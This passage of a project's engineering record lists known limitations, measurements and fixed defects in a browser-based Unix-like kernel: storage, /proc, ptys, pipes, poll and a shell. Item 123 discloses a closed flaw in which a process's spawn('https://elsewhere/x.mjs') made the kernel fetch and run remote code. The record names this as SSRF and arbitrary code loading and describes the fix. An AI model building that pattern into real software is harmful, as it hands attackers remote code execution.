M2 was verified in eight rounds. Each round's attacks found defects the previous round's fix had not
covered, and the record of *how* that converged is in `MILESTONES.md` §M2 because it is the useful
part. These are what remain. Every one has an address and a reproduction, because the alternative —
a limitation nobody wrote down — is the outcome M2's own spec names as the bad one: *discovering a
data-consistency property after a user has files*.

Three kinds, filed differently. A **defect** is wrong and unfixed. A **permitted** behaviour is a
recorded decision with a cost. A **structural** item needs a mechanism M2 does not own.

61. **STRUCTURAL — the in-memory apply is not under the volume lock.** A metadata op applied inside
    a snapshot's window lands in both the image and the journal, and the next mount refuses the
    duplicate. `src/kernel/calls.mjs:171-190` applies synchronously in `decide()` and journals
    after; the volume lock covers the record and not the apply. Closing it means `metaOp` taking the
    volume lock, which crosses the `calls`/`store` boundary. Reachable without a crash only while a
    snapshot is in flight. **Surfaced:** the next mount reports it.
62. **PERMITTED — the boot mount cannot report a blob the metadata names and the directory lacks.**
    `BOOT_CFG` does not set `sweepBlobs`, so `store.mjs` passes `blobs: null` to fsck at boot. The
    reason is constraint 33: Safari enumerates OPFS directory names at 0.60 ms each, so 10k names
    is ~6 s, and constraint 33 already requires orphan collection to live on an idle task or an
    explicit fsck rather than at boot. **Surfaced:** an explicit fsck reports it; the mount does not.
63. **PERMITTED — slack is reported and never reclaimed.** A blob longer than its published size is
    listed in `fsck`'s `long` arm with its reclaimable bytes, and the mount is not refused: the
    bytes above the published size are not data, and a mount must not write. **Surfaced:** yes, by
    `fsck`; it persists until that generation is superseded.
64. **STRUCTURAL — the lock lint proves taker membership, not coverage.** `scripts/fsfuzz.py`'s
    rules catch a `withInode` call outside the declared takers and a taker called from inside the
    module, which is what makes the deadlock rule enforceable. They cannot see a durable
    read-then-mutate that simply never calls `withInode` at all. The defence against that is the
    mechanical await enumeration recorded in `MILESTONES.md` §M2, which is a measurement rather than
    a gate.
65. **STRUCTURAL — the harness cannot force an interleave inside one syscall's own `await`, and no
    in-session check can produce a true mid-operation crash.** Every crash-shaped state in the
    proofs is injected page-side, because a kernel's own fd teardown commits a dirty description and
    so cannot leave one. The per-inode lock removes the hazard *within* a mount; the CAS is what
    defends a replayed record after one.
66. **PERMITTED — a burned journal sequence stops replay at the hole until the next snapshot.** A
    failed append burns its number rather than rolling back, because a later caller may already hold
    `seq + 1`. The trade is deliberate: without the burn, the first failed append refuses every
    record for the life of the mount. A snapshot clears it. **Surfaced:** the mount reports the
    discarded tail.
67. **PERMITTED — a write whose syscall teardown refused can still become durable.**
    `src/kernel/kernel.mjs` answers the in-flight call with the teardown errno and then closes the
    fds *without* awaiting, because constraint 14 forbids awaiting there — `terminate()` offers no
    chance to finish. The ~2 s quarantine is what makes it survivable. This is the tension between
    constraints 14 and 23, not a defect with a local fix.
68. **STRUCTURAL — `restage` re-copies the whole base per attempt**, so a commit that loses its base
    *n* times costs *n+1* full-file copies for one `fsync`. Unpriced above small files; the
    per-inode lock makes a loss happen at most once within a mount, which is why it has not been
    measured. `readRebases` and `restages` are counted in the storage stats.
69. **STRUCTURAL — the staged generation's modification log grows with the number of disjoint dirty
    ranges** a description writes between its copy-up and its commit. Contiguous and overlapping
    writes coalesce, so a sequential writer is one entry however many calls it makes; a scattered
    writer is not bounded and nothing checks it.
70. **STRUCTURAL — no registered check exercises `O_APPEND` from two processes**, and `pwrite` under
    `O_APPEND` is unchecked. The registered check is one process with two descriptions, serial.
    POSIX and Linux disagree about whether `pwrite` appends under `O_APPEND`; this implementation
    honours the explicit offset, which is POSIX, and says so where it is decided.
71. **STRUCTURAL — the explicit `fsck` takes no volume lock**, so it can read the journal while an
    append is in flight and report a torn record on a healthy volume. Low: the figure it produces is
    conservative in the safe direction — it reports a problem that is not there, rather than missing
    one that is.

## What M3 measured

Chrome 157.0.8103.52 / macOS 26.7.2 / Apple M2 Pro unless a row names a different harness. The two
trace figures were taken under **Node 18.20.2 on darwin/arm64**, not in Chrome, and say so — the
numbers are of one typed-array write loop, which is the same shape of work in both agents, but the
figure has not been retaken in the browser.

72. **A trace record costs 19.4 ns when the timestamp is passed in, and 56.0 ns when the record
    reads its own clock.** `Date.now()` is 52.9 ns and `performance.now()` is 69.0 ns, against nine
    typed-array stores at 9.0 ns — so the clock read is 85% of a self-timing record. The dispatcher
    already reads `performance.now()` twice per syscall for its own service accounting, so entry
    and exit hand those two values to the ring and the trace adds **no clock read at all**.
    `node bench/m3-trace/probe.mjs`.
    **This corrects `MILESTONES.md` M3's 4 ns figure, which is ~5× low.** The conclusion it
    supported survives and the arithmetic changes: two records per syscall is 38.8 ns against a
    14 µs syscall, so tracing costs **0.28%** rather than 0.03%, and is still cheap enough to be
    always on with no flag.
73. **A record is 32 bytes, and that is derived rather than chosen.** `MILESTONES.md` M3 states a
    1 MiB ring holds 32,768 records, and 1 MiB / 32,768 is 32. `src/kernel/trace.mjs`'s `selfTest`
    asserts the two agree, so a layout change fires an assertion instead of leaving a normative
    document wrong. The 16 MiB floor is 524,288 records.
74. **A generated file whose content is computed per read cannot publish a size.** `stat` on
    `/proc/<pid>/status` reported 147 bytes and the following `read` returned 145: the file carries
    the process's syscall counters, so reading it advances them and the generator ran twice with
    different answers. Such a file therefore reports **size 0**, which is what Linux's own `/proc`
    does. `fstat` on an open description reports an exact size, because the bytes were snapshotted
    at `open` and that length is stable for the life of the fd — the two calls answer differently
    on purpose. `www/m3.html` proof `proc_files`; `src/kernel/synth.mjs` `#info`.
75. **The kernel's account of a process must be stamped after the program's data, never before.**
    The result row spread a program's return over `pid`, `calls`, `replies` and `errors`, so a
    program returning a field called `pid` relabelled its own row — a `go` dispatched to pid 1 came
    back as pid 2. Beyond the confusion, it is a forgery surface: those four fields are the
    kernel's statement about a process and a process must not be able to write them.
    `src/kernel/kernel.mjs`, the `result` arm.
76. **The harness is a storage provider, so `scripts/serve.py` must serve byte ranges.**
    `src/kernel/providers.mjs`'s `local` row points at the page's own origin, and before this the
    server answered a ranged request with 200 and the whole file — the `unpkg.com` failure of
    constraint-adjacent note in `docs/LEARNING-MODE.md` §5, reproduced locally. The capability probe
    correctly refused to mount `/usr` over it. Single ranges only; multipart and unsatisfiable
    ranges are 416. `scripts/check.py`'s recording handler subclasses that one, so both gained it,
    and the witness counts 206 as served — a 206 body is a fragment and is deliberately not
    byte-compared against disk.

## What M3 left open, on the record

Same three kinds as M2's list above: a **defect** is wrong and unfixed, a **permitted** behaviour is
a recorded decision with a cost, a **structural** item needs a mechanism M3 does not own.

77. **STRUCTURAL — a symlink cannot cross a mount. CLOSED; SEE 329.** As M3 left it: a symlink was
    resolved inside the filesystem that held it, so one on the OPFS volume pointing into `/proc`
    resolved against the OPFS volume and reached ENOENT. This entry said closing it "means the walk
    itself consulting the mount table at every component", and **that was the wrong price**: the
    walk consults the table once per CROSSING, not once per component, because only an absolute
    symlink target can leave a tree. `src/fs/vfs.mjs` hands one back as `CrossMount` and
    `walkCrossings` re-routes it. `SynthFS.lstat` still throws EIO rather than return a LINK node,
    so a generated filesystem that grew a symlink fails loudly instead of half-working — which is
    why the only mounts that can hold one are `/` and `/tmp`.
78. **PERMITTED — `/usr` costs its whole size in memory, and the mount is atomic.** Every object in
    the manifest is read at boot and held; a refusal anywhere refuses the whole mount. That is what
    makes the second negative control possible — "the mount must fail loudly, never silently serve
    an empty `/usr`" — and it is **not** a design for a large read-only volume. A real one wants the
    lazy ranged read `providers.mjs` already implements, a cache, and a description kind that can
    block on it. `src/kernel/providerfs.mjs` says so where the policy is set.
79. **PERMITTED — `/proc/<pid>/cwd` and `/proc/<pid>/fd/<n>` are files, not symlinks.** Linux makes
    both symlinks. They are files holding the facts here because constraint 77 means a generated
    symlink could not be followed, and because an fd on a pipe or a window has no path to point at
    in the first place.
80. **PERMITTED — `/tmp` reuses the VFS, so POSIX semantics have one implementation.**
    `src/kernel/tmpfs.mjs` is a `VFS` instance for the metadata plus a `Map` from inode to bytes,
    and `F_TMP` is a writable synchronous description kind. Writing a second filesystem would have
    been two renderers of one fact, and the second would be the one with the permission bug. The
    size goes through the VFS's own `OP.COMMIT` rather than a poke at `inode.size`, so that field
    keeps one writer. It is bounded (64 MiB by default, ENOSPC past it) because a tmpfs with no
    limit lets one process exhaust the renderer's heap and take every other process with it — the
    same argument as constraint 17's process cap. **The sticky bit is stored and not enforced:**
    the root is 0o1777 as `/tmp` is everywhere, and the VFS has no sticky rule, so the mode is
    honest and the protection is not.
81. **STRUCTURAL — there is no `chdir`, so every process's cwd is `/`.** `src/kernel/table.mjs`
    records that the `cwd` field is M2's and the call that moves it is M3's; M3 made the field
    OBSERVABLE through `/proc/<pid>/cwd` and did not add the call. The field is read live, so a
    `chdir` would be a handler and nothing else — `absoluteOf` in `calls.mjs` already resolves every
    relative path against `p.cwd`.
82. **PERMITTED — a directory cannot be opened without `O_DIRECTORY`, which diverges from Linux.**
    `src/fs/vfs.mjs`'s `openDecision` refuses a directory with EISDIR unless `dirOk` is set, and M3
    made `src/kernel/synth.mjs` match it so this system has ONE answer to "can I open a directory".
    On Linux `open(dir, O_RDONLY)` succeeds and `read` on the fd is EISDIR; here the refusal moves
    to `open`. The divergence is the VFS's and predates M3 — the generated filesystems followed
    POSIX until M3 noticed the two disagreeing, with `ls /proc` working without the flag and
    `ls /tmp` not. The stricter rule won because it is the established semantics of a shipped
    milestone, and because a caller that has to remember which mount it is on has no portable `ls`
    at all. Reconciling it with POSIX means changing the VFS and re-verifying M2.
83. **PERMITTED — unlinking an open `/tmp` file frees its bytes, and the description then
    answers ESTALE.** POSIX keeps an unlinked file alive until the last descriptor closes. M2
    decided not to for the OPFS volume and to refuse consistently under one name instead
    (`src/abi.mjs` ESTALE), and the tmpfs matches it — a filesystem that chose differently would
    make the behaviour of an unlinked open file depend on which mount it was on. Reachable in three
    syscalls: open, write, unlink, read. `bench/m3-tmpfs/probe.mjs` asserts all three refusals.
    An earlier comment in `#bytesOf` claimed this state meant a kernel bug, which was wrong, and
    the review that caught it is why the assertion exists.
84. **STRUCTURAL — a `..` whose lexically-normalized form lands in another mount is resolved
    lexically.** The mount lookup must normalize to pick a mount — without walking the tree there
    is no way to know which subtree a `..` lands in — so `stat("/nonexistent/../tmp")` SUCCEEDS,
    while `stat("/nonexistent/../")` correctly answers ENOENT because it stays on the root volume
    and the VFS walks it per component. The root mount is handed the path with `..` intact for
    exactly that reason (`src/kernel/calls.mjs` `resolveMount`); every other mount has no symlinks,
    so the lexical answer is the right one there. Same family as constraint 77: the walk does not
    consult the mount table. `bench/m3-fs/program.mjs` `regress` asserts both halves.
85. **DEFECT — the mountpoints have no backing directory, so `ls /` does not show them.**
    `/proc`, `/dev`, `/tmp` and `/usr` exist in the mount table and not in the root volume's
    directory, so a `readdir` of `/` lists neither. Every path INTO them resolves, because the
    mount table is consulted before the walk. Fixing it means either creating the directories on
    the volume at boot — which a read-only mount cannot do — or having `readdir` splice in the
    mountpoints rooted one level below the directory being read. The second is right and is not
    done.

## What M4's prerequisite experiment measured

Chrome 157.0.8103.52 / macOS 26.7.2 / Apple M2 Pro. `bench/m4-intr/probe.py`. This is the
measurement `MILESTONES.md` §"Open experiments" owed before M4 and called the weakest point in the
cancellation design.

86. **`Atomics.notify` CANNOT interrupt a thread inside a synchronous OPFS read.** Measured: the
    notify woke **0 workers** while the target was inside a chunked `read()` loop, against a
    baseline where the same notify woke 1 worker parked in `Atomics.wait` with a 0.15 ms wake
    latency. The mechanism is not a limitation to work around — a thread inside a synchronous call
    is not in `Atomics.wait`, so there is nothing to wake. The flag is latched and observed only at
    the next point the thread chooses to look, which in the chunked loop was the next chunk
    boundary.
87. **`read()` is nevertheless INTR-capable as `docs/ABI.md` documents, because of where the
    handles live.** Since M0b the sync access handles are in the kernel's I/O worker (constraints
    58–59), so the CALLING PROCESS parks in `Atomics.wait` and is fully interruptible: the kernel
    replies `ST_INTR` and drops the late answer by CALLID. The I/O worker's read runs to completion
    and its result is discarded. **The delay a signal waits for is the chunk in flight, measured at
    10 µs p99** for the ABI's 64 KiB `MAX_INLINE` cap (0.005 ms median). So the ABI is honest and
    the cost of Ctrl-C during a file read is bounded by one chunk.
    **This is the constraint that retires the experiment, and it is a stronger result than the
    question expected:** the design was already right, for a reason the question did not consider.
88. **A blocking call MUST park in `Atomics.wait`, never inside a synchronous call.** The direct
    consequence of 86 for M4: a pipe read with no data cannot be served by anything that blocks the
    thread, because such a call cannot be interrupted at all and Ctrl-C on `sleep 100 | cat` is one
    of M4's own proofs. It must park on the process's SEQ word like every other blocking call and be
    woken by the kernel.
89. **The I/O worker MUST keep its reads chunked at `MAX_INLINE`.** One unchunked 16 MiB read blocks
    it for **2.67 ms p99** (1.7 ms median), and every other process's signal waits for it — the same
    head-of-line argument as constraint 58's `fsync`, at a different scale. Measured per size:
    64 KiB 0.005 ms median / 0.010 p99; 1 MiB 0.040 / 0.140; 16 MiB 1.725 / 2.910.

## What M4 found in the code it built on

90. **DEFECT (fixed) — `spawn` assigned `ppid` nowhere, so three mechanisms were unreachable.**
    `src/kernel/table.mjs` initialised it to 0 and nothing ever wrote it, so `waitpid` could only
    ever return `-ECHILD`, `parkParent` and teardown's parent-wake had no live caller, and
    `setpgid`'s "or your child" clause could never be true. Nothing inherited `pgid` or `sid`
    either, so every process was its own group and `kill(-pgid)` could not reach a pipeline — which
    M4's own Ctrl-C proof requires. A child now inherits ppid, pgid, sid, cwd and credentials from
    its parent; a page-spawned process still has none, which is right for a process the supervisor
    started.
91. **DEFECT (fixed) — teardown's parent-wake replied without removing the child from the live
    set.** The `reapForParent` path removed it; teardown's did not. So a parent waiting on two
    children was answered with the FIRST child's pid twice and never saw the second. Both paths now
    go through one `detachChild`. The defect was unreachable until constraint 90 was fixed, which
    is why it was wrong: newly-live code is where the bugs are.
92. **DEFECT (fixed) — a pipe's open-end counts were raised per HOLDER and dropped per
    DESCRIPTION.** `KIND_OPS.close` fires once, when the last reference to a description goes, but
    the counts were incremented once per process that inherited it. A pipeline therefore left
    `writers` at 1 after its only writer had exited, and the reader parked on an EOF that could
    never arrive — with no error anywhere, because a parked reader is a legitimate state. POSIX's
    rule is about file DESCRIPTIONS: a pipe has exactly one read description and one write
    description, and `dup`, `dup2` and spawn-inheritance only add references, so each end is 0 or 1.
93. **DEFECT (fixed) — a file description must not carry the slot of the process that created
    it.** The pipe descriptions recorded their creator so the pipe could reply to a parked call.
    But a description is SHARED — `dup` aliases it and a spawned child inherits it — so the child's
    read parked a record against its parent and replied to the parent. The ops rows are handed the
    calling process on every call, which is the only correct answer.
94. **A process starts with fd 0 free, so `pipe2` can return fd 0 as the read end.** `spawn`
    installs the sink on 1 and 2 and deliberately leaves 0 unopened so a `read(0)` is EBADF rather
    than a silent zero, and `fds.add` hands out the lowest free fd. A caller that then treats 0 as
    stdin wires its pipeline backwards: measured, a stage dup'd fd 0 onto fd 0 and then closed it
    as "the pipe fd". **A process building a pipeline MUST open its own stdin first.** M5's shell
    has to do this or inherit the bug.
95. **The per-fd in-flight budget is RELEASED when a call parks, not held for its duration.** The
    budget bounds outstanding kernel I/O per description, and `chargeFd`'s own comment names "a
    kernel that never settles would hold a slot forever" as its hazard — a parked pipe read is
    exactly that, by design and indefinitely. What bounds parked records instead is the process
    table: a process has one futex word and one outstanding call, so a pipe holds at most one
    record per process and processes are capped by constraint 17. Holding the charge would instead
    make the 65th blocking reader on a shared pipe get ENOBUFS, which is a different and
    undocumented contract.
96. **A parked call is signalled by returning `null` from an ops row, and `null` MUST be tested
    before any numeric use.** `null >= 0` is true and `null | 0` is 0, so a parked read left to
    fall through answered the caller 0 — which on a pipe means EOF. A reader that was supposed to
    wait would have seen end-of-file.
97. **DEFECT (fixed) — `detachChild` before `scheduleFree` made a process slot unreclaimable.**
    `scheduleFree`'s timer freed the slot only `if (table.byPid.get(slot.pid) === slot)`, and
    `detachChild` had just removed that entry — so `table.free` never ran, `slots[index]` stayed
    non-null forever and the SAB, ctl and worker were never released. After `PROC_CAP` such
    children every `spawn` returns `-EAGAIN` permanently. The headline path reaches it: a parent
    parked in `waitpid` while its child exits. The free is now keyed on slot identity in the
    allocation array. `reapForParent` had the same ordering and became reachable with constraint 90.
98. **DEFECT (fixed) — a fatal SIGPIPE answered the call, and the pipe then answered it again.**
    `#epipe` raised the signal and returned `-EPIPE`; a SIG_DFL SIGPIPE reaps the slot, so
    teardown's `answerInflight` had already replied. The handler's return produced a SECOND
    `reply()` for one call. `reply` is the single writer of `G_INFLIGHT`, so the depth gauge drifted
    negative and `depthAll[bucket]` was indexed with a negative bucket; `replies` and `errors` were
    double-counted, breaking the issued == replied identity the `syscall` check asserts. The parked
    path had the same bug with a weaker guard — it tested `ctl`, which `table.free` nulls two
    seconds later, instead of the sequence. Both now return the file's "already answered" signal.
    **The host probe could not see either, because its fake `raise` did not reap.** A fake that is
    gentler than the real thing tests a world that does not exist.
99. **DEFECT (fixed) — `getpgid` ignored its argument and returned the caller's group.** So a shell
    could not ask which group it had just put a pipeline into. Latent until constraint 90: with no
    pgid inheritance every process was its own group, which made the caller's answer
    indistinguishable from the target's for every pid that existed.
100. **An fd ceiling is load-bearing, not tidiness.** `OPEN_MAX` is 1024. The fd table is a plain
    array indexed by fd, so a `dup2` or a `spawn` file action naming fd 2^30 grew it to a billion
    entries — and `spawn`'s inheritance loop and `teardown`'s fd sweep both walk `fds.length` ON
    THE KERNEL THREAD. One process could therefore wedge the kernel for everyone, which constraint
    56 gives it 200 ms to do before every parked process declares the kernel dead. Enforced in
    `FileTable.add` and `.set`, in `dup2`, and in `decodeSpawnRequest`. `pipe2`'s own `if (rfd < 0)`
    guards were dead branches until this existed: there was no EMFILE path at all.
101. **DEFECT (fixed) — a faulting process became a ZOMBIE without `recordExit` or teardown.** The
    fault arm assigned the state directly, so `exitKind` stayed -1 and `packStatus(-1, 0)` gave a
    parent's `waitpid` a status meaning neither exited nor killed. Worse, teardown never ran, so the
    faulted process kept its fds open and a pipeline peer parked on an EOF that could never arrive —
    constraint 92's symptom, reachable by any child whose program throws. It now goes through
    `reap` with SIGABRT.
102. **DEFECT (fixed) — an interrupted `spawn` left an orphan child running.** `later`'s seq guard
    drops the answer when the caller has moved on, so the child was created, armed to run, and its
    pid returned to nobody. The comment claimed a reap that did not exist. It is now reaped where
    it is still the kernel's to undo.

## What M4b built, and what it found

103. **DEFECT (fixed) — teardown decremented an fd refcount ONCE PER DESCRIPTION, not per fd.**
    The sweep deduplicated by description, on the reasoning that "a dup'd description is closed
    once" — which the refcount already guarantees, since `--d.refs <= 0` fires exactly once. What
    the dedup actually did was LEAK a reference: `FileTable.add`, `.set` and `dup2` all raise
    `refs` once per fd and `FileTable.close` lowers it once per fd, so a process holding one
    description on two fds left `refs` at 1 forever. **Harmless until M4b**, because the only
    shared description was the sink and its close is a no-op. With a pty slave on fd 0 and fd 1 —
    which is what a terminal stage holds — the slave end never closed, `slaves` never reached 0,
    and the master's reader parked on an EOF that could never arrive. No error anywhere: the
    symptom was a process stuck in `read`, and the kernel's park dump is what located it.
104. **A pty's two ends are two description kinds, because the directions are not symmetric.**
    `write(master)` is INPUT and runs the line discipline; `write(slave)` is OUTPUT and goes
    straight to the master's queue. `read(slave)` takes processed input, in canonical mode only
    whole lines; `read(master)` takes the program's output plus the echo. One kind with a direction
    flag would make every op branch on it.
105. **The line discipline's ORDER is load-bearing: signals, then editing, then echo, then
    buffering.** A signal character echoed before it was recognised leaves a stray `^C` in the
    output; one buffered first is delivered to the program as data. Neither shows up as an error —
    both show up as a terminal that behaves oddly. `bench/m4b-pty/probe.mjs` demonstrates both
    mutations failing.
106. **`ICANON` and `ECHO` semantics are specified in NO authored document.** `MILESTONES.md` M4
    specifies exactly one behaviour of the discipline: ISIG with VINTR must raise SIGINT on the
    foreground group even when the UI is wedged. Everything else — line buffering, ERASE, KILL,
    VEOF, CR LF echo, the destructive backspace-space-backspace — is **POSIX's default taken as an
    assumption**, and `src/kernel/pty.mjs` says so where it is implemented rather than presenting
    it as design. `docs/ABI.md` additionally requires `VMIN` and `VTIME` in the struct; they are
    carried and **no behaviour reads them**, which is stated at the declaration.
107. **A pty with no foreground group DROPS a signal rather than broadcasting it.** `fgPgid` 0
    means "nobody". The alternative — delivering Ctrl-C to every process when the terminal has no
    foreground group — is a keystroke killing the system.
108. **`ioctl` implements exactly two requests**, `TIOCGPGRP` and `TIOCSPGRP`, and answers -EINVAL
    for the rest. POSIX carries `tcgetpgrp`/`tcsetpgrp` through `ioctl`, so inventing a syscall for
    a fact `ioctl` already names would be new ABI surface for nothing. A `TIOCSPGRP` naming a group
    that does not exist is ESRCH, and one in another session is EPERM — otherwise a process could
    aim a terminal's Ctrl-C across a session boundary.
109. **`poll` is required by constraint 42 and is absent from `MILESTONES.md` M4's build list.**
    The constraint is normative — "`poll()` MUST be the single wait primitive over fds" — because a
    process has one futex word and one outstanding call, so one terminal plus a pipe cannot
    otherwise wake it. M4b implements it for that reason. Parked polls live in ONE list,
    re-evaluated from `reply` because that is the single funnel every state change passes through;
    a new pollable kind therefore cannot forget to notify. The list holds at most one entry per
    process, so the sweep is O(processes polling) — constraint 18's O(interested), not O(N).
110. **A `poll` that times out must publish its `revents` before answering**, which is why it has
    its own timer rather than `setTimer`'s. `setTimer` replies 0 itself, and only the poll handler
    knows the record layout.
111. **`SIGWINCH` is raised only when the size actually CHANGED.** A program re-asserting the size
    it already has has not been resized, and a spurious SIGWINCH makes every full-screen program
    redraw.
112. **One ring implementation, `src/fs/ring.mjs`.** It was inline in the pipe until the pty needed
    three more queues, and four hand-written rings is four places for the wrap to be wrong — a push
    that straddles the end of the buffer is two copies, and the second is the one a hand-written
    ring forgets. Pure, so `fsfuzz.py` lints it.
113. **A resource and its accounting are acquired in the order that cannot leak.** `dup` raised the
    description's refcount and THEN asked for an fd, so a table at `OPEN_MAX` answered -EMFILE with
    the count permanently one high — and a kind's `close` op fires only when the last reference
    goes, so it never fired. A pipe whose writer count never drops leaves its reader parked on an
    EOF that cannot arrive, which is constraint 92's deadlock reached by a different route. The
    same shape in `open`'s async arm leaked an OPFS **sync access handle**, which is an exclusive
    lock per file: a retryable errno made one file unopenable by any process for the lifetime of
    the page. Take the slot first, then the reference; release the host resource on every arm that
    can still fail.
114. **A handler's own side effect may answer its call, and the second reply must be dropped at the
    funnel.** A pty operation signals the foreground group, and a fresh pty's foreground group is
    its OPENER's — so a resize issued before a shell has moved it raises SIGWINCH on the process
    making the call. `raiseOne` interrupts the in-flight call, and `finish` then replied to the
    handler's return as well: two SEQ bumps and two `G_INFLIGHT` decrements for one call, which
    drives the depth gauge negative and breaks the issued == replied identity `check_syscall`
    asserts. The guard is in `finish`, which all three dispatchers and `later` return through, so
    a handler added later cannot forget it. The drop is COUNTED (`answeredDuringCall`) rather than
    silent, because a guard that hides the class it prevents is the next defect.
115. **Readiness that changes without a `reply` must wake parked polls explicitly.** Constraint 109
    hooks the wake on `reply` so no pollable kind can forget it, and teardown is the one path that
    moves readiness and does not reply — its only `reply` runs BEFORE the fd sweep that drops a
    pipe's `writers` or a pty's `slaves` to 0. A peer parked in `poll` over a dying process's pipe
    waited out its own timeout, or waited forever where it had asked to block, for an event that
    had already happened. The sweep now wakes polls after `pollForget`.
116. **A negative `poll` timeout is INFINITE.** `poll(NULL, 0, -1)` was answered 0 immediately,
    which is a busy-wait where the caller asked to block — the one shape where a program spins the
    kernel by doing exactly what POSIX says. It parks with an empty set instead, which no fd can
    make ready, so only a signal or teardown ends it.
117. **"Parked" is not a state name.** `/proc/<pid>/status`'s `state` is `running` for every process
    that is not a zombie, so two checks asserting a process was blocked in `read` and in `poll`
    were asserting only that it had not exited — and sampled it immediately after the write that
    was meant to park it, so they raced it too. Parked is TWO facts: a call outstanding (`calls`
    one ahead of `replies`) and WHICH call. The syscall number is published in `status` for that
    reason, and the checks wait for it rather than sampling once.
118. **An iteration cap is not a wait.** The stage behind the milestone's headline behaviour —
    Ctrl-C reaching a process spinning in a compute loop — spun for 200,000 iterations and then
    exited normally, which on this machine beat the orchestrator's keystroke about 1 run in 4. The
    proof then failed with `killed: false, code: 0`. A process that must be alive when an event
    arrives is bounded by WALL CLOCK, and the ceiling is the error path: returning at all is the
    failure, so it names itself in the exit code.
119. **A fix in a module is unverified until the path a user reaches calls it.** `Pty.writable`
    answered POLLOUT correctly from the day it was written and `pollOne` still carried an
    unconditional `revents |= POLLOUT`, so the kernel's `poll` kept telling a slave with a full
    16 KiB output ring that it could write. A unit probe calling the new method directly passed,
    and the one caller that mattered had not been changed. This is constraint 100's rule — a
    mechanism with no live caller is unverified — in the harder form: a mechanism with a TEST
    caller and no production caller looks verified.
120. **`d.get(a) == d.get(b)` passes when both are absent**, because `None == None`. Two clauses in
    `check_m4b` compared a measured errno to the constant it should equal, with both travelling in
    the same evidence object — so one typo in the page would have removed both halves together and
    left the clause green. A comparison between two fields read out of a reported object asserts
    presence first.
121. **A bench page that boots a kernel per proof should SHUT EACH ONE DOWN, not just terminate
    it** — and doing so did NOT fix the flake it was reached for, which is the more useful half of
    this entry. `worker.terminate()` on the kernel orphans every process worker the kernel
    created: a terminated worker's nested workers are collected eventually, not promptly, and
    `www/m4b.html` boots thirteen kernels. So the kernel answers a `shutdown` message by reaping
    every live slot through the path `end-process` already uses, and the page waits for the
    acknowledgement before it terminates. That is right on its own terms.
    **It is not the cause of the flake.** `www/m4b.html` reports BROKEN with a page-level
    `timed out waiting for spawned` about 1 run in 12, and the rate was unchanged by the sweep:
    11 of 12 with it, 11 of 12 without it, and **11 of 12 on the committed tree at 11 proofs
    rather than 13** — so it is not the proof count either. Measured with
    `scripts/check.py --only m4b` in loops of 12, Chrome killed and 1 s given to exit between
    runs. THE CAUSE IS NOT IDENTIFIED. It fails closed: the harness reports a run it could not
    measure, never a pass.
122. **A proof whose failure mode is a HANG reports nothing.** The fd-table proof asks through
    `poll` with a deadline and not through `read`, because a leaked description reference leaves
    the reader with no EOF to see — a `read` would park forever, ending the check as BROKEN with
    no expectations, indistinguishable from a harness fault. Where an infinite park is the only
    way to assert the thing (teardown's wake, which a finite timeout's own rescan would answer),
    the ORCHESTRATOR owns the deadline: it waits a bounded number of rounds, kills the stage, and
    reports `wokenByTeardown: false`. A check has to be able to fail, not wedge.

## M5 — the shell and ten programs

123. **A process-supplied path reached `fetch`.** Until M5, `SYS_spawn` resolved its caller's path
    with `new URL(path, self.location.href)` and fetched it — and `new URL` IGNORES the base for a
    string carrying a scheme, so `spawn("https://elsewhere/x.mjs")` from any unprivileged process
    made the kernel issue a request from the browser's network position and then EVALUATE the reply
    as a program. That is both the SSRF primitive `src/kernel/providers.mjs` is written to deny —
    "there is no path by which a process-supplied string becomes a request origin" — and arbitrary
    remote code load, in the one call that creates processes. Closed by `src/kernel/exec.mjs`: a
    program path is resolved through the mount table and the bytes come from the mount. The page's
    own `t: "spawn"` keeps its URL, because the page is the supervisor and already holds the
    kernel's whole surface. Asserted by `www/m5.html`'s `no_url` section over six spellings,
    including `/src/bin/true.mjs` — a real file on the server that is NOT in this system's
    filesystem, so a kernel that still reached the network would spawn that one and nothing else.
124. **`/usr/bin` is rows in a manifest, not a special case.** `src/kernel/providerfs.mjs`'s
    committed table gained eleven rows and nothing else changed: the mount name has no extension
    and the provider path does, so `/usr/bin/ls` is a program and `src/bin/ls.mjs` is the file this
    repository keeps it in. M3's own comment predicted this shape ("M5 puts ten programs in
    `/usr/bin` by adding rows here, not by changing anything below") and it held.
125. **A program's only linkable import is an ABSOLUTE specifier.** A program image is a Blob URL
    with an opaque path, so a RELATIVE specifier inside it has no base to resolve against.
    `bench/m4-fs/program.mjs` imported `"../../src/abi.mjs"`, which the page's URL-based loader
    resolves and the filesystem loader cannot: left verbatim, the blob's import failed INSIDE the
    child, so every stage of M4's pipelines faulted with SIGABRT, `/proc` said `never issued a
    syscall`, and 23 expectations in an already-proved milestone went red with nothing anywhere
    naming a specifier. `linkProgram` now REFUSES such a program with -ENOEXEC and a note carrying
    the specifier. An absolute `/src/abi.mjs` works under both loaders and costs no fetch: it
    resolves to the URL `src/libos/process.mjs` already has in its module map.
126. **The exec loader's buffer is shared, so its reads are serialized.** A durable-volume program
    is read through `Store.readFd` into ONE kernel-owned SAB registered with the I/O worker under a
    negative view id. Two processes calling `SYS_spawn` in the same tick are two `later()` bodies
    that interleave at every await, and both would read into offset 0: each would assemble a
    mixture of the two programs and fail as a syntax error naming a line in neither file. A promise
    chain in `makeExec` is the whole fix; the view id is negative so it cannot collide with a pid.
127. **The image cache is content-addressed.** Keyed on FNV-1a of the bytes plus the length, never
    on the path: a path key serves a stale image after the file behind it changes, which is exactly
    what a shell writing a program and then running it does. Two programs with identical text share
    one Blob and a rewritten program gets a new one, with no invalidation logic to get wrong.
128. **`cd` needed a syscall; `getcwd` did not.** `slot.cwd` has existed since M2, was inherited at
    spawn and was otherwise immovable, so `cd` was not expressible — and a shell whose working
    directory cannot change is not a shell. `SYS_chdir` is 47, appended. There is deliberately no
    `getcwd`: `/proc/<pid>/cwd` already publishes the answer through calls that exist, and
    `src/bin/sh.mjs` reads it that way. The stored value is LEXICALLY normalized (`cd -L`), which
    is what every shell does for its own working directory.
129. **The exec check runs inside the filesystem that owns the file.** `openDecision` gained
    `wantX` rather than the loader reading `mode & 0o111` itself, because `src/fs/vfs.mjs`'s `#may`
    is the only thing that knows root ignores read and write but still needs an execute bit. A
    check in the loader would have been a second permission model, and the two would have disagreed
    about group ownership on the first file that had any. The generated filesystems check ANY
    execute bit, and that is stated where it happens: their nodes own no uid or gid worth
    consulting.
130. **A shell must not die of the keystroke it forwards.** The line discipline raises SIGINT on the
    terminal's foreground group; while the shell waits for a line that group is the shell's own, so
    Ctrl-C at a prompt is delivered to it and at SIG_DFL it is fatal — measured, the shell was
